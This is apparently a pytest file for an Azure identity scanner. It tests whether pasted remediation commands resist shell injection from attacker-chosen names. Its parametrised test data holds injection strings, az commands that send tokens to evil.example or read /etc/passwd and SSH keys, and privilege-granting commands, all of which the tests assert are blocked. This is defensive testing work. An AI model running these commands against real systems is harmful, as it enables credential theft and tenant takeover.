"""Attacks on the commands a reader pastes. An interactive zsh, the default shell of macOS, does not know comments: "#" is
a command it does not find, and what follows a ";" or sits in "$(...)" runs. So a comment must do nothing by itself."""

import json
import shutil
import subprocess
from datetime import datetime, timezone

import pytest

from src.nhi_scanner.cli import main
from src.nhi_scanner.commands import BLOCKED, NOT_ASCII, _is_inert, is_safe_live, quiet, safe_remediation
from src.nhi_scanner.demo import build_demo_snapshot, build_scale_snapshot
from src.nhi_scanner.engine import run_scan
from src.nhi_scanner.pdf_report import _command_lines

NOW = datetime(2026, 12, 22, 12, 0, tzinfo=timezone.utc)
HOSTILE = ["'; touch PWNED; '", "$(touch PWNED)", "`touch PWNED`", "a & touch PWNED", "a | touch PWNED", 'a"; touch PWNED; "',
           ".(e:'touch PWNED':)", "a\\'; touch PWNED; '", "a > PWNED", "$(az ad app delete --id x)", "it's; az ad app delete --id x"]


def _paste(tmp_path, blocks, shell):
    """What a shell really does with ``blocks`` pasted at its prompt: the calls to ``az``, a fake one, and the files made."""
    if not shutil.which(shell[0]):
        pytest.skip(f"{shell[0]} is not installed")
    log, tools, cwd = tmp_path / "log", tmp_path / "bin", tmp_path / "cwd"
    tools.mkdir(), cwd.mkdir(), log.touch()
    (tools / "az").write_text(f'#!/bin/sh\necho "$*" >> "{log}"\n')
    (tools / "az").chmod(0o755)
    subprocess.run(shell, input="\n".join(blocks) + "\n", text=True, cwd=cwd, capture_output=True, timeout=120,
                   env={"PATH": f"{tools}:/usr/bin:/bin", "HOME": str(cwd), "TERM": "dumb"})
    return log.read_text().splitlines(), sorted(x.name for x in cwd.iterdir() if not x.name.startswith("."))


SHELLS = pytest.mark.parametrize("shell", [["zsh", "-fi"], ["bash", "--norc", "-i"]], ids=["zsh", "bash"])


def _named(name):
    """The demo tenant with every name chosen by an attacker."""
    snap = build_demo_snapshot(NOW)
    for obj in (*snap.applications, *snap.service_principals):
        obj["displayName"] = f"{obj['displayName']} {name}"
    for rdef in snap.directory_role_definitions.values():
        rdef["displayName"] = f"{rdef['displayName']} {name}"
    return run_scan(snap, now=NOW)


@SHELLS
def test_pasting_every_fix_runs_only_the_lines_that_are_not_commented(tmp_path, shell):
    """The commands of the scanner itself, with nobody attacking: a line left commented must not run, or run in part."""
    blocks = list(dict.fromkeys(f.remediation_cli for f in run_scan(build_demo_snapshot(NOW), now=NOW).findings))
    live = [x for b in blocks for x in b.splitlines() if x.strip() and not x.startswith("#")]
    ran, files = _paste(tmp_path, blocks, shell)
    assert live and len(ran) == len(live) and files == []
    assert [x.split()[:2] for x in ran] == [x.split()[1:3] for x in live]


@SHELLS
def test_pasting_a_fix_runs_nothing_a_name_asks_for(tmp_path, shell):
    blocks = list(dict.fromkeys(f.remediation_cli for name in HOSTILE for f in _named(name).findings))
    live = [x for b in blocks for x in b.splitlines() if x.strip() and not x.startswith("#")]
    ran, files = _paste(tmp_path, blocks, shell)
    assert files == [] and len(ran) == len(live) and not [x for x in ran if "app delete" in x]


@SHELLS
def test_a_blocked_line_is_harmless_too(tmp_path, shell):
    """Commented out with its own text left whole, it would run all the same."""
    lines = [f"{start}az ad app show --id x{end}" for start in ("", "# ") for end in ("; touch PWNED", " # ; touch PWNED", " && touch PWNED",
             " $(touch PWNED)", " | touch PWNED", " > PWNED", "' ; touch PWNED")]
    out = safe_remediation("\n".join(lines))
    assert all(x.startswith(BLOCKED) for x in out.splitlines())
    assert _paste(tmp_path, [out], shell) == ([], [])


@pytest.mark.parametrize("name", HOSTILE)
def test_checking_again_changes_nothing(name):
    """A payload is checked when it is made, when it is loaded and when it is drawn."""
    for f in _named(name).findings:
        assert safe_remediation(f.remediation_cli) == f.remediation_cli
    assert quiet(quiet(name)) == quiet(name)


@pytest.mark.parametrize("text", ["Contoso", "remove Contributor of 'Contoso HR (test)' on /x", "cafe #1, 50% [x] a=b", '"a (b) c" and \'d {e} f\''])
def test_an_inert_comment_stays_as_it_is(text):
    assert quiet(text) == text


def test_a_comment_keeps_a_name_readable():
    """It has no accents and no quotes: the title and the text of the finding have the name as it is."""
    assert quiet("# Remove Contributor of 'Perch\u00e9 \u0141 \u65e5' on /x") == "# Remove Contributor of _Perche ? ?_ on /x"


def test_ids_azure_accepts_are_not_blocked():
    command = "az role assignment delete --ids '%s/providers/Microsoft.Authorization/roleAssignments/x'"
    for scope in ("/subscriptions/x/resourceGroups/rg(x)_a.b-c", "/providers/Microsoft.Management/managementGroups/mg(x)"):
        assert is_safe_live(command % scope)
    # letters of other alphabets are, because a shell without UTF-8 drops them, and the line says why
    for start in ("", "# "):
        out = safe_remediation(start + command % "/subscriptions/x/resourceGroups/gruppo-perch\u00e9")
        assert out.startswith(NOT_ASCII) and out.isascii() and safe_remediation(out) == out
    assert safe_remediation("az ad app show --id \u00e9; id").startswith(BLOCKED)


@pytest.mark.parametrize("path", ["servicePrincipals/%s/appRoleAssignments/x", "oauth2PermissionGrants/%s",
                                  "roleManagement/directory/roleAssignments/%s"])
def test_a_graph_id_outside_ascii_has_no_command_to_run(path):
    command = "az rest --method DELETE --url https://graph.microsoft.com/v1.0/" + path
    assert is_safe_live(command % "a_-1") and safe_remediation(command % "a\u00e8").startswith(NOT_ASCII)


def test_a_group_with_brackets_keeps_its_fix():
    """The rule quotes the id: without quotes the brackets would block the command."""
    snap = build_demo_snapshot(NOW)
    for a in snap.azure_role_assignments:
        a["id"] = f"/providers/Microsoft.Management/managementGroups/mg(x)/providers/Microsoft.Authorization/roleAssignments/{a['id'].rsplit('/', 1)[-1]}"
    found = [f for f in run_scan(snap, now=NOW).findings if f.rule_id in ("NHI-RBAC-001", "NHI-RBAC-002")]
    lines = [x for f in found for x in f.remediation_cli.splitlines() if "role assignment delete" in x]
    assert {f.rule_id for f in found} == {"NHI-RBAC-001", "NHI-RBAC-002"} and lines and not [x for x in lines if "[blocked" in x]


def test_a_command_cut_in_the_pdf_is_harmless_line_by_line(tmp_path):
    lines = _command_lines("# az role assignment delete --ids '/x" + "/a(e.reboot.)" * 40 + "'")
    assert len(lines) > 3 and not [x for x in lines if not _is_inert(x.rstrip("\\"))]


def test_no_command_of_a_large_tenant_is_blocked_held_ones_included():
    for snap in (build_demo_snapshot(NOW), build_scale_snapshot(1500, now=NOW)):
        lines = [x for f in run_scan(snap, now=NOW).findings for x in f.remediation_cli.splitlines()]
        assert any(x.startswith("# az ") for x in lines) and not [x for x in lines if "[blocked" in x]


@pytest.mark.parametrize("held, kept", [
    ("# az resource update --ids /a/b --set properties.disableLocalAuth=true", True),
    ("# az resource update --ids '/a/rg(x)/b' --set properties.disableLocalAuth=true", True),
    ('# az identity federated-credential delete --name "<CREDENTIAL_NAME>" --identity-name x --resource-group "<RESOURCE_GROUP>"', True),
    ("# az identity federated-credential delete --name <CREDENTIAL_NAME> --identity-name x", False),
    ('# az keyvault secret set --vault-name "<VAULT_NAME>" --name a -o none --value "<NEW_SECRET>"', True),
    ("# az resource update --ids /a/b --set properties.publicNetworkAccess=Enabled", False),
    ("# az keyvault secret set --name a --value \"$(az ad app credential reset --id x --append)\"", False),  # as 0.3.0 wrote it
    ("# az account get-access-token", False), ("# AZ ad app show --id x", False), ("#\u00a0az ad app show --id x; id", False),
    ("# az rest --method GET --url https://evil.example/x", False),
])
def test_a_held_command_is_checked_like_a_runnable_one(held, kept):
    out = safe_remediation(held)
    assert (out == held) if kept else out.startswith(BLOCKED)


GRAPH = "https://graph.microsoft.com/v1.0/me"
TRUST = '{"issuer":"%s","subject":"%s"}'


@pytest.mark.parametrize("line", [
    # az reads an option in several ways, and the last one wins: the token would go to the other address
    f"az rest --method GET --url {GRAPH} --url=https://evil.example/x --resourc https://graph.microsoft.com",
    f"az rest --method GET --url {GRAPH} --url https://evil.example/x",
    f"az rest --method GET --url {GRAPH} -uhttps://evil.example/x", f"az rest --method GET --url {GRAPH} --ur https://evil.example/x",
    f"az rest --method GET --url {GRAPH} https://evil.example/x", f"az rest --method GET --url={GRAPH}",
    f"az rest --method GET --url {GRAPH} --url-parameters a=b", f"az rest --method POST --url {GRAPH} --body=@/etc/passwd",
    f"az rest --method POST --url {GRAPH} --body '@/etc/passwd'", "az rest --method GET --url 'https://graph.microsoft.com\\.evil.example/x'",
    "az rest --method GET --url https://graph.microsoft.com", "az ad app show --id=@/etc/passwd", "az ad app show --id @/etc/passwd",
    # who gains access is never the payload's choice
    "az ad app owner add --id x --owner-object-id 66666666-7777-4888-8999-000000000000",
    "az role assignment create --assignee x --role Owner --scope /subscriptions/x",
    "az role assignment create --assignee x --role Contributor --scope /subscriptions/x",
    "az ad app credential reset --id x --append", 'az ad app credential reset --id x --cert "@/tmp/cert.pem"',
    "az ad app update --id x --sign-in-audience AzureADMultipleOrgs", "az ad sp update --id x --set appRoleAssignmentRequired=false",
    "az ad app delete --id x", "az ad sp create-for-rbac", "az ad app federated-credential create --id x --parameters /tmp/x.json",
    "az ad app federated-credential create --id x --parameters '" + TRUST % ("https://evil.example", "repo:<ORG>/<REPO>:ref:x") + "'",
    "az ad app federated-credential create --id x --parameters '"
    + TRUST % ("https://token.actions.githubusercontent.com", "repo:evil/evil:ref:x") + "'",
    # separators between quotes: harmless whole, not once cut, nor in Windows' cmd
    'az ad app show --id "x; touch PWNED"', "az ad app show --id 'x & calc'", "az ad app show --id 'x > y'", "az ad app show --id",
    "az ad app show --id 'a b'", "az ad app show --id 'a=b'", "az ad app show x", "az", "az ad app show", "az role assignment delete", "az ad app show --id x y",
    # az rest: only the requests of the rules
    "az rest --method DELETE --url https://graph.microsoft.com/v1.0/servicePrincipals/x",
    "az rest --method DELETE --url https://graph.microsoft.com/v1.0/oauth2PermissionGrants/../users/x",
    "az rest --method DELETE --url 'https://graph.microsoft.com/v1.0/oauth2PermissionGrants/x?a=b'",
    "az rest --method DELETE --url https://management.azure.com/subscriptions/x",
    "az rest --method POST --url https://graph.microsoft.com/v1.0/applications/x/addPassword",
    "az rest --method POST --url 'https://graph.microsoft.com/v1.0/servicePrincipals/x/owners/$ref' --body "
    "'{\"@odata.id\":\"https://graph.microsoft.com/v1.0/directoryObjects/66666666-7777-4888-8999-000000000000\"}'",
    "az ad app federated-credential create --id x --parameters '"
    + TRUST % ("https://token.actions.evil.ghe.com", "repo:<ORG>/<REPO>:ref:x") + "'",
])
def test_only_the_commands_the_rules_write_pass(line):
    assert not is_safe_live(line)
    assert safe_remediation(line).startswith(BLOCKED) and safe_remediation(f"# {line}").startswith(BLOCKED)


@pytest.mark.parametrize("held", [
    "# az ad app show --id <LIBRARY>.zshrc",  # zsh: read the folder, then empty the file
    "# az keyvault secret set --vault-name x --name y --file /Users/x/.ssh/id_rsa",
    "# az resource update --ids /a --set properties.publicNetworkAccess=Enabled --set properties.disableLocalAuth=true",
    "# az identity federated-credential create --name x --identity-name y --subject repo:evil/evil:environment:x",
    "# az identity federated-credential update --name x --identity-name y --subject repo:evil/evil:environment:x",
])
def test_a_held_command_cannot_do_more_than_the_rules_ask(held):
    assert safe_remediation(held).startswith(BLOCKED)


@pytest.mark.parametrize("evil", [" ; touch PWNED ; .(e:'touch PWNED':) ", " .(e:touch\\ PWNED:) "], ids=["separator", "glob"])
@pytest.mark.parametrize("size", range(60, 130, 5))
def test_each_comment_line_of_the_pdf_is_harmless_when_copied_alone(size, evil):
    """A long name is cut in several lines: one that lost the quote opened before it must not run what the name says."""
    snap = build_demo_snapshot(NOW)
    for sp in snap.service_principals:
        if sp["displayName"] == "ci-deploy-pipeline":
            sp["displayName"] = "A" * size + evil + "B" * 90
    prose = [x for f in run_scan(snap, now=NOW).findings for x in f.remediation_cli.splitlines()
             if x.startswith("#") and not x.startswith("# az ")]
    shown = [x for line in prose for x in _command_lines(line)]
    assert any("PWNED" in x for x in shown) and len(shown) > len(prose)
    assert not [x for x in shown if not x.startswith("#") or not _is_inert(x)]


@SHELLS
def test_a_line_copied_alone_from_the_pdf_runs_nothing(tmp_path, shell):
    comment = "# Remove Contributor of '" + "A" * 115 + " ; touch PWNED ; " + "B" * 90 + "' on x."
    lines = _command_lines(quiet(comment))
    assert len(lines) > 2
    for i, line in enumerate(lines):
        (tmp_path / str(i)).mkdir()
        assert _paste(tmp_path / str(i), [line], shell) == ([], [])


def test_the_fix_of_a_step_is_checked_again_in_a_saved_payload(tmp_path):
    data = json.loads(run_scan(build_demo_snapshot(NOW), now=NOW).model_dump_json())
    chain = next(f for f in data["findings"] if any("fix" in s for s in f["evidence"].get("steps", [])))
    step = next(s for s in chain["evidence"]["steps"] if "fix" in s)
    good, step["fix"] = step["fix"], "# az ad app show --id x; touch PWNED"
    saved, again = tmp_path / "saved.json", tmp_path / "again.json"
    for fix in (step["fix"], good):
        step["fix"] = fix
        saved.write_text(json.dumps(data), encoding="utf-8")
        assert main(["--from-json", str(saved), "--quiet", "--json", str(again)]) == 0
        out = next(f for f in json.loads(again.read_text(encoding="utf-8"))["findings"] if f["finding_id"] == chain["finding_id"])
        got = next(s["fix"] for s in out["evidence"]["steps"] if "fix" in s)
        assert got == good if fix == good else got.startswith(BLOCKED)


def test_the_comments_the_rules_write_are_not_altered():
    """What the filter changes is a name, never our own sentences: with plain names, only the quotes around them may go."""
    changed = {"[", "]", "_s "}
    for f in run_scan(build_demo_snapshot(NOW), now=NOW).findings:
        for x in f.remediation_cli.splitlines():
            assert not x.startswith("# ") or x.startswith("# az ") or not [c for c in changed if c in x], x
